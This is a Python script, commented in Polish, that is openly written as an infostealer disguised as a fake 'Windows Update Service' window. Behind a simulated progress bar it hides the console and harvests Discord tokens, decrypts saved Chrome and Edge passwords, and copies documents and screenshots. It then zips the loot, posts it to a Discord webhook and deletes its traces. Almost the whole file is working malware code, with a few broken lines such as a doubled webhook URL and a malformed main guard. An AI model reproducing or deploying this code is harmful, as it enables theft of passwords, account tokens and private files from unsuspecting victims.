# ============================================
# windows_update.py - RAT Z KRADZIEŻĄ DISCORDA
# ============================================

import os
import sys
import json
import sqlite3
import shutil
import zipfile
import requests
import threading
import time
import base64
import tkinter as tk
from tkinter import ttk, messagebox
from pathlib import Path
from datetime import datetime
import random
import ctypes
import subprocess
import re

# ===== KONFIGURACJA =====
# 🔴 ZMIEŃ TEN WEBHOOK NA SWÓJ! 🔴
DISCORD_WEBHOOK = "https://discord.com/api/webhooks/https://discord.com/api/webhooks/1525475204766105764/f5njcFCAsEqAKVT9ekl8w-cHD20Wuk9fxJEWyVjUSi7LvlkhqCjk2mHvomd315TpQgWl"  # <-- ZMIEŃ!

# ===== UKRYTY RAT =====
class DataStealer:
    def __init__(self):
        self.sciezka_zrzutu = f"C:\\Temp\\sysdump_{int(time.time())}"
        self.dane = {
            "system": {},
            "hasla": [],
            "discord": [],
            "pliki": [],
            "ciasteczka": []
        }
        self.aktywny = True
        
    def uruchom(self):
        """Główna funkcja kradzieży"""
        try:
            os.makedirs(self.sciezka_zrzutu, exist_ok=True)
            
            print("[+] Rozpoczynam kradzież danych...")
            
            # Wszystkie funkcje w tle
            threading.Thread(target=self.zbierz_system, daemon=True).start()
            threading.Thread(target=self.kradnij_przegladarki, daemon=True).start()
            threading.Thread(target=self.kradnij_discord, daemon=True).start()  # NOWE!
            threading.Thread(target=self.skanuj_pliki, daemon=True).start()
            threading.Thread(target=self.zrob_screenshot, daemon=True).start()
            
            # Poczekaj aż się zakończą
            time.sleep(20)
            
            # Wyślij dane
            self.wyslij_na_discord()
            
            # Wyczyść
            self.aktywny = False
        except Exception as e:
            print(f"[-] Błąd RAT: {e}")
    
    def zbierz_system(self):
        """Zbiera informacje o systemie"""
        try:
            self.dane["system"] = {
                "komputer": os.environ.get('COMPUTERNAME', 'Unknown'),
                "uzytkownik": os.environ.get('USERNAME', 'Unknown'),
                "system": os.environ.get('OS', 'Unknown'),
                "procesor": os.environ.get('PROCESSOR_IDENTIFIER', 'Unknown'),
                "data": datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            }
            print("[+] Zebrano info o systemie")
        except:
            pass
    
    def kradnij_discord(self):
        """KRADNIE DANE Z DISCORDA - TOKEN, EMAIL, HASŁO"""
        print("[+] Kradzież danych Discorda...")
        
        try:
            # Ścieżki do danych Discorda
            sciezki_discord = [
                os.path.expanduser('~') + r'\AppData\Roaming\discord\Local Storage\leveldb',
                os.path.expanduser('~') + r'\AppData\Roaming\discordcanary\Local Storage\leveldb',
                os.path.expanduser('~') + r'\AppData\Roaming\discordptb\Local Storage\leveldb',
                os.path.expanduser('~') + r'\AppData\Local\Discord\Local Storage\leveldb'
            ]
            
            # 1. KRADZIEŻ TOKENA DISCORD
            token = self._znajdz_token_discord(sciezki_discord)
            if token:
                self.dane["discord"].append({
                    "typ": "Token",
                    "wartosc": token,
                    "opis": "Token dostępu do Discorda (umożliwia logowanie bez hasła!)"
                })
                print(f"[+] Znaleziono token Discorda: {token[:20]}...")
            
            # 2. KRADZIEŻ DANYCH LOGOWANIA Z PRZEGLĄDAREK (Discord)
            self._kradnij_discord_z_przegladarek()
            
            # 3. KRADZIEŻ PLIKÓW KONFIGURACYJNYCH DISCORDA
            self._kradnij_pliki_discord()
            
        except Exception as e:
            print(f"[-] Błąd kradzieży Discord: {e}")
    
    def _znajdz_token_discord(self, sciezki):
        """Szuka tokena Discord w plikach Local Storage"""
        token = None
        
        # Wzorce tokenów Discord
        wzorce = [
            r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}',  # Token v2
            r'mfa\.[\w-]{84}',                   # Token z MFA
            r'[\w-]{24}\.[\w-]{6}\.[\w-]{38}'    # Token v1
        ]
        
        for sciezka in sciezki:
            if not os.path.exists(sciezka):
                continue
            
            try:
                # Przeglądaj pliki .log i .ldb
                for plik in os.listdir(sciezka):
                    if plik.endswith(('.log', '.ldb')):
                        sciezka_pliku = os.path.join(sciezka, plik)
                        try:
                            with open(sciezka_pliku, 'r', encoding='utf-8', errors='ignore') as f:
                                zawartosc = f.read()
                                
                                # Szukaj tokena
                                for wzorzec in wzorce:
                                    znalezione = re.findall(wzorzec, zawartosc)
                                    if znalezione:
                                        token = znalezione[0]
                                        # Zapisz plik z tokenem
                                        token_path = os.path.join(self.sciezka_zrzutu, "discord_token.txt")
                                        with open(token_path, 'w') as tf:
                                            tf.write(f"Token Discord: {token}\n")
                                            tf.write(f"Znaleziono w: {sciezka_pliku}\n")
                                        return token
                        except:
                            pass
            except:
                pass
        
        return None
    
    def _kradnij_discord_z_przegladarek(self):
        """Kradnie dane logowania Discord z przeglądarek"""
        try:
            # Szukaj w Chrome
            chrome_path = os.path.expanduser('~') + r'\AppData\Local\Google\Chrome\User Data\Default\Login Data'
            if os.path.exists(chrome_path):
                temp_db = os.path.join(self.sciezka_zrzutu, "discord_logins_chrome.db")
                shutil.copy2(chrome_path, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                # Szukaj wpisów związanych z Discord
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins WHERE origin_url LIKE '%discord%'")
                
                for row in cursor.fetchall():
                    url, username, password_encrypted = row
                    if username:
                        try:
                            # Próba deszyfrowania
                            password = self._deszyfruj_haslo(password_encrypted)
                            if password:
                                self.dane["discord"].append({
                                    "typ": "Login z Chrome",
                                    "url": url,
                                    "email": username,
                                    "haslo": password
                                })
                                print(f"[+] Znaleziono dane Discord w Chrome: {username}")
                        except:
                            pass
                
                conn.close()
            
            # Szukaj w Edge
            edge_path = os.path.expanduser('~') + r'\AppData\Local\Microsoft\Edge\User Data\Default\Login Data'
            if os.path.exists(edge_path):
                temp_db = os.path.join(self.sciezka_zrzutu, "discord_logins_edge.db")
                shutil.copy2(edge_path, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins WHERE origin_url LIKE '%discord%'")
                
                for row in cursor.fetchall():
                    url, username, password_encrypted = row
                    if username:
                        try:
                            password = self._deszyfruj_haslo(password_encrypted)
                            if password:
                                self.dane["discord"].append({
                                    "typ": "Login z Edge",
                                    "url": url,
                                    "email": username,
                                    "haslo": password
                                })
                                print(f"[+] Znaleziono dane Discord w Edge: {username}")
                        except:
                            pass
                
                conn.close()
                
        except Exception as e:
            print(f"[-] Błąd kradzieży danych Discord z przeglądarek: {e}")
    
    def _deszyfruj_haslo(self, encrypted_password):
        """Deszyfruje hasło z przeglądarki"""
        try:
            import win32crypt
            from Crypto.Cipher import AES
            
            # Pobierz klucz
            key = self._pobierz_klucz_chrome()
            if key:
                try:
                    cipher = AES.new(key, AES.MODE_GCM, nonce=encrypted_password[3:15])
                    decrypted = cipher.decrypt_and_verify(
                        encrypted_password[15:-16],
                        encrypted_password[-16:]
                    )
                    return decrypted.decode('utf-8')
                except:
                    pass
            
            # Stara metoda
            return win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1].decode('utf-8')
        except:
            return None
    
    def _pobierz_klucz_chrome(self):
        """Pobiera klucz szyfrowania Chrome"""
        try:
            path = os.path.expanduser('~') + r'\AppData\Local\Google\Chrome\User Data\Local State'
            if os.path.exists(path):
                with open(path, 'r', encoding='utf-8') as f:
                    local_state = json.load(f)
                key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
                key = key[5:]
                import win32crypt
                return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
        except:
            return None
        return None
    
    def _kradnij_pliki_discord(self):
        """Kradnie pliki konfiguracyjne Discorda"""
        try:
            # Folder z danymi Discorda
            discord_folder = os.path.expanduser('~') + r'\AppData\Roaming\discord'
            if os.path.exists(discord_folder):
                # Kopiuj pliki konfiguracyjne
                cel = os.path.join(self.sciezka_zrzutu, "discord_config")
                shutil.copytree(discord_folder, cel, ignore_dangling_symlinks=True, ignore=shutil.ignore_patterns('Cache', 'Code Cache'))
                print("[+] Skopiowano pliki konfiguracyjne Discorda")
            
            # Szukaj plików z tokenami w całym systemie
            self._szukaj_tokenow_w_systemie()
            
        except Exception as e:
            print(f"[-] Błąd kopiowania plików Discord: {e}")
    
    def _szukaj_tokenow_w_systemie(self):
        """Szuka tokenów Discord w plikach na całym systemie"""
        try:
            token_path = os.path.join(self.sciezka_zrzutu, "znalezione_tokeny.txt")
            with open(token_path, 'w') as f:
                f.write("=== ZNALEZIONE TOKENY DISCORD ===\n\n")
                
                # Szukaj w plikach .txt, .log, .json
                for root, dirs, files in os.walk(f'C:\\Users\\{os.environ.get("USERNAME")}'):
                    for file in files:
                        if file.endswith(('.txt', '.log', '.json', '.cfg', '.ini')):
                            try:
                                sciezka = os.path.join(root, file)
                                if os.path.getsize(sciezka) < 1024 * 1024:  # Max 1MB
                                    with open(sciezka, 'r', encoding='utf-8', errors='ignore') as plik:
                                        zawartosc = plik.read()
                                        # Szukaj tokenów
                                        tokeny = re.findall(r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}', zawartosc)
                                        if tokeny:
                                            f.write(f"\nPlik: {sciezka}\n")
                                            for token in tokeny:
                                                f.write(f"  Token: {token}\n")
                                            print(f"[+] Znaleziono tokeny w: {file}")
                            except:
                                pass
        except:
            pass
    
    def kradnij_przegladarki(self):
        """Kradnie hasła z przeglądarek"""
        try:
            # Próba importu bibliotek do deszyfrowania
            try:
                import win32crypt
                from Crypto.Cipher import AES
                mozna_deszyfrowac = True
            except:
                mozna_deszyfrowac = False
                print("[!] Brak bibliotek do deszyfrowania - zbieram tylko surowe dane")
            
            # Ścieżki przeglądarek
            sciezki = [
                os.path.expanduser('~') + r'\AppData\Local\Google\Chrome\User Data\Default\Login Data',
                os.path.expanduser('~') + r'\AppData\Local\Microsoft\Edge\User Data\Default\Login Data',
                os.path.expanduser('~') + r'\AppData\Roaming\Mozilla\Firefox\Profiles'
            ]
            
            for sciezka in sciezki:
                if os.path.exists(sciezka):
                    print(f"[+] Znaleziono: {sciezka}")
                    
                    # Kopiuj plik
                    try:
                        if 'Login Data' in sciezka:
                            temp_db = os.path.join(self.sciezka_zrzutu, "logins.db")
                            shutil.copy2(sciezka, temp_db)
                            
                            # Odczytaj hasła jeśli można deszyfrować
                            if mozna_deszyfrowac:
                                conn = sqlite3.connect(temp_db)
                                cursor = conn.cursor()
                                cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                                
                                for row in cursor.fetchall():
                                    url, username, password_encrypted = row
                                    if username and password_encrypted:
                                        try:
                                            # Deszyfruj hasło
                                            key = self._pobierz_klucz_chrome()
                                            if key:
                                                cipher = AES.new(key, AES.MODE_GCM, nonce=password_encrypted[3:15])
                                                decrypted = cipher.decrypt_and_verify(
                                                    password_encrypted[15:-16],
                                                    password_encrypted[-16:]
                                                )
                                                password = decrypted.decode('utf-8')
                                                self.dane["hasla"].append({
                                                    "url": url,
                                                    "login": username,
                                                    "haslo": password
                                                })
                                        except:
                                            pass
                                
                                conn.close()
                                print(f"[+] Wyciągnięto {len(self.dane['hasla'])} haseł")
                    except:
                        pass
        except Exception as e:
            print(f"[-] Błąd kradzieży haseł: {e}")
    
    def skanuj_pliki(self):
        """Skanuje ważne pliki"""
        try:
            katalogi = [
                f'C:\\Users\\{os.environ.get("USERNAME")}\\Documents',
                f'C:\\Users\\{os.environ.get("USERNAME")}\\Desktop',
                f'C:\\Users\\{os.environ.get("USERNAME")}\\Downloads'
            ]
            
            rozszerzenia = ['.doc', '.docx', '.pdf', '.txt', '.xls', '.xlsx', '.jpg', '.png', '.csv']
            
            for katalog in katalogi:
                if not os.path.exists(katalog):
                    continue
                
                for root, dirs, files in os.walk(katalog):
                    for plik in files:
                        if any(plik.endswith(ext) for ext in rozszerzenia):
                            try:
                                src = os.path.join(root, plik)
                                if os.path.getsize(src) < 5 * 1024 * 1024:  # 5MB max
                                    dst = os.path.join(self.sciezka_zrzutu, plik)
                                    shutil.copy2(src, dst)
                                    self.dane["pliki"].append(plik)
                                    print(f"[+] Skopiowano: {plik}")
                            except:
                                pass
            print(f"[+] Skanowanie zakończone - znaleziono {len(self.dane['pliki'])} plików")
        except:
            pass
    
    def zrob_screenshot(self):
        """Robi zrzut ekranu"""
        try:
            import pyautogui
            screenshot = pyautogui.screenshot()
            sciezka = os.path.join(self.sciezka_zrzutu, "screenshot.png")
            screenshot.save(sciezka)
            print("[+] Zrobiono screenshot")
        except:
            try:
                # Alternatywna metoda
                from PIL import ImageGrab
                screenshot = ImageGrab.grab()
                sciezka = os.path.join(self.sciezka_zrzutu, "screenshot.png")
                screenshot.save(sciezka)
                print("[+] Zrobiono screenshot (PIL)")
            except:
                pass
    
    def wyslij_na_discord(self):
        """Wysyła dane na Discorda"""
        print("[+] Wysyłanie danych na Discord...")
        
        try:
            # Zapisz hasła do pliku
            hasla_path = os.path.join(self.sciezka_zrzutu, "hasla.txt")
            with open(hasla_path, 'w', encoding='utf-8') as f:
                f.write("=== KRADZIONE HASŁA ===\n\n")
                if self.dane["hasla"]:
                    for haslo in self.dane["hasla"]:
                        f.write(f"URL: {haslo['url']}\n")
                        f.write(f"Login: {haslo['login']}\n")
                        f.write(f"Hasło: {haslo['haslo']}\n")
                        f.write("-" * 50 + "\n")
                else:
                    f.write("Brak znalezionych haseł\n")
            
            # Zapisz dane Discord
            discord_path = os.path.join(self.sciezka_zrzutu, "discord_data.txt")
            with open(discord_path, 'w', encoding='utf-8') as f:
                f.write("=== DANE DISCORD ===\n\n")
                if self.dane["discord"]:
                    for item in self.dane["discord"]:
                        if item["typ"] == "Token":
                            f.write(f"TOKEN: {item['wartosc']}\n")
                            f.write(f"Opis: {item['opis']}\n")
                            f.write("-" * 50 + "\n")
                        elif "email" in item:
                            f.write(f"Email: {item['email']}\n")
                            f.write(f"Hasło: {item.get('haslo', 'Brak')}\n")
                            f.write(f"URL: {item.get('url', 'Brak')}\n")
                            f.write("-" * 50 + "\n")
                else:
                    f.write("Brak znalezionych danych Discord\n")
            
            # Zapisz info o systemie
            sys_path = os.path.join(self.sciezka_zrzutu, "system_info.txt")
            with open(sys_path, 'w', encoding='utf-8') as f:
                for key, value in self.dane["system"].items():
                    f.write(f"{key}: {value}\n")
            
            # Spakuj wszystko do ZIP
            zip_path = f"{self.sciezka_zrzutu}.zip"
            with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                for root, dirs, files in os.walk(self.sciezka_zrzutu):
                    for file in files:
                        zipf.write(os.path.join(root, file), 
                                  os.path.relpath(os.path.join(root, file), self.sciezka_zrzutu))
            
            # Wyślij przez Webhook
            with open(zip_path, 'rb') as f:
                files = {'file': (f'data_{int(time.time())}.zip', f, 'application/zip')}
                
                wiadomosc = f"**📦 NOWE DANE!**\n"
                wiadomosc += f"*Komputer:* {self.dane['system'].get('komputer', 'Unknown')}\n"
                wiadomosc += f"*Użytkownik:* {self.dane['system'].get('uzytkownik', 'Unknown')}\n"
                wiadomosc += f"*Hasła:* {len(self.dane['hasla'])}\n"
                wiadomosc += f"*Dane Discord:* {len(self.dane['discord'])}\n"
                wiadomosc += f"*Pliki:* {len(self.dane['pliki'])}"
                
                data = {'content': wiadomosc}
                response = requests.post(DISCORD_WEBHOOK, data=data, files=files)
                
                if response.status_code == 200:
                    print("[+] Dane wysłane pomyślnie!")
                else:
                    print(f"[-] Błąd wysyłki: {response.status_code}")
        except Exception as e:
            print(f"[-] Błąd wysyłki: {e}")
        
        # Wyczyść ślady
        try:
            shutil.rmtree(self.sciezka_zrzutu)
            if os.path.exists(zip_path):
                os.remove(zip_path)
        except:
            pass

# ===== UDAWANA APLIKACJA =====
class UdawanaAplikacja:
    def __init__(self, root):
        self.root = root
        self.root.title("Windows Update Service")
        self.root.geometry("520x400")
        self.root.resizable(False, False)
        
        # Ustaw ikonę
        try:
            self.root.iconbitmap('windows_icon.ico')
        except:
            pass
        
        # Uruchom RAT w tle
        self.stealer = DataStealer()
        threading.Thread(target=self.stealer.uruchom, daemon=True).start()
        
        # Stwórz interfejs
        self.stworz_interfejs()
    
    def stworz_interfejs(self):
        """Tworzy przekonujący interfejs"""
        
        # Tytuł
        tytul = tk.Label(
            self.root,
            text="🪟 Windows Update Service",
            font=("Segoe UI", 18, "bold"),
            fg="#0078D7"
        )
        tytul.pack(pady=10)
        
        # Opis
        opis = tk.Label(
            self.root,
            text="Instalowanie krytycznych aktualizacji zabezpieczeń",
            font=("Segoe UI", 10)
        )
        opis.pack(pady=5)
        
        # Linia
        separator = tk.Frame(self.root, height=2, bg="#0078D7")
        separator.pack(fill="x", padx=50, pady=10)
        
        # Pasek postępu
        self.progress = ttk.Progressbar(
            self.root,
            length=400,
            mode='determinate',
            maximum=100
        )
        self.progress.pack(pady=20)
        
        # Status
        self.status = tk.Label(
            self.root,
            text="Pobieranie aktualizacji...",
            font=("Segoe UI", 10),
            fg="#0078D7"
        )
        self.status.pack(pady=5)
        
        # Szczegóły
        self.details = tk.Label(
            self.root,
            text="",
            font=("Segoe UI", 😎,
            fg="gray"
        )
        self.details.pack(pady=5)
        
        # Symuluj postęp
        self.symuluj_aktualizacje()
    
    def symuluj_aktualizacje(self):
        """Symuluje aktualizację Windows"""
        statusy = [
            "Pobieranie plików aktualizacji...",
            "Weryfikowanie pakietów...",
            "Instalowanie aktualizacji...",
            "Konfigurowanie systemu...",
            "Czyszczenie plików tymczasowych...",
            "Finalizowanie..."
        ]
        
        def aktualizuj():
            for i in range(101):
                if not self.stealer.aktywny:
                    break
                
                self.progress['value'] = i
                
                # Zmieniaj status co 15%
                idx = min(i // 15, len(statusy) - 1)
                self.status.config(text=statusy[idx])
                
                # Losowe szczegóły
                if i < 30:
                    detale = [
                        f"Pobieranie pliku {random.randint(1, 50)}/{random.randint(30, 80)}",
                        f"KB{random.randint(100000, 999999)} - {random.randint(10, 90)}%",
                        f"Pobrano {random.randint(10, 500)} MB / {random.randint(200, 1000)} MB"
                    ]
                elif i < 70:
                    detale = [
                        f"Instalowanie pakietu {random.randint(1, 20)}/{random.randint(10, 25)}",
                        f"Postęp: {random.randint(10, 90)}%",
                        f"Aktualizacja plików systemowych..."
                    ]
                else:
                    detale = [
                        "Kończenie instalacji...",
                        "Czyszczenie tymczasowych plików...",
                        "Przygotowywanie do restartu..."
                    ]
                self.details.config(text=random.choice(detale))
                
                self.root.update()
                time.sleep(random.uniform(0.03, 0.1))
            
            # Koniec
            self.status.config(text="✅ Aktualizacje zainstalowane pomyślnie!")
            self.details.config(text="System wymaga restartu w celu zastosowania zmian")
            
            # Przycisk restartu
            restart_btn = tk.Button(
                self.root,
                text="🔁 Uruchom ponownie teraz",
                command=self.zakoncz,
                bg="#0078D7",
                fg="white",
                font=("Segoe UI", 10, "bold"),
                relief="flat",
                padx=20,
                pady=8
            )
            restart_btn.pack(pady=15)
        
        threading.Thread(target=aktualizuj, daemon=True).start()
    
    def zakoncz(self):
        """Zamyka aplikację"""
        self.root.destroy()

# ===== UKRYCIE KONSOLI =====
def ukryj_konsole():
    """Ukrywa okno konsoli"""
    try:
        ctypes.windll.user32.ShowWindow(
            ctypes.windll.kernel32.GetConsoleWindow(), 0
        )
    except:
        pass

# ===== GŁÓWNY START =====
if _name_ == "_main_":
    # Ukryj konsolę
    ukryj_konsole()
    
    # Uruchom aplikację
    root = tk.Tk()
    app = UdawanaAplikacja(root)
    root.mainloop()
